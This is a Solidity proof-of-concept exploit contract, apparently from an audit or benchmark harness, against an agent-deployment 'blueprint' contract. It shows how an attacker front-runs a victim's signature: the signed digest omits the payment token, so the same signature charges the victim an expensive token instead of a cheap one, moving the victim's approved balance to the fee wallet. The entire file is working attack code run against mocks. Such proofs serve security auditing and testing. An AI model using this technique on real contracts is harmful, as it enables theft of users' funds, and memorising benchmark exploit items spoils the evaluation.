// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_225_L07_r2 is ExhibitHarness {
    MockERC20 internal xpToken;
    address internal xpVictim;
    address internal xpFeeWallet;

    uint256 internal constant XP_CHEAP_COST = 10e18;
    uint256 internal constant XP_EXPENSIVE_COST = 1000e18;
    bytes32 internal constant XP_PROJ = keccak256("frontrun-project");
    string internal constant XP_PROPOSAL = "proposal";
    string internal constant XP_SERVER = "app.crestal.network";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);

        xpFeeWallet = blueprint.feeCollectionWalletAddress();
        xpVictim = vm.addr(0xA11CE);

        _configureTokens();

        xpToken.mint(xpVictim, XP_EXPENSIVE_COST);
        vm.prank(xpVictim);
        xpToken.approve(address(blueprint), type(uint256).max);

        _victim(xpVictim);
        _attacker(address(0xB0B));
        _protocol(xpFeeWallet);
        _measureToken(address(xpToken));

        bytes memory sig = _sign();

        vm.prank(address(0xB0B));
        blueprint.createAgentWithTokenWithSig(
            XP_PROJ, XP_PROPOSAL, address(0), XP_SERVER, address(xpToken), sig
        );

        assertEq(xpToken.balanceOf(xpVictim), 0, "victim did not pay expensive token");
        assertEq(
            xpToken.balanceOf(xpFeeWallet),
            XP_EXPENSIVE_COST,
            "fee wallet did not receive expensive cost"
        );
    }

    function _configureTokens() private {
        xpToken = new MockERC20();

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.addPaymentAddress(address(xpToken));

        blueprint.setCreateAgentTokenCost(address(mockToken), XP_CHEAP_COST);
        blueprint.setCreateAgentTokenCost(address(xpToken), XP_EXPENSIVE_COST);
    }

    function _sign() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(XP_PROJ, XP_PROPOSAL, XP_SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        return abi.encodePacked(r, s, v);
    }
}

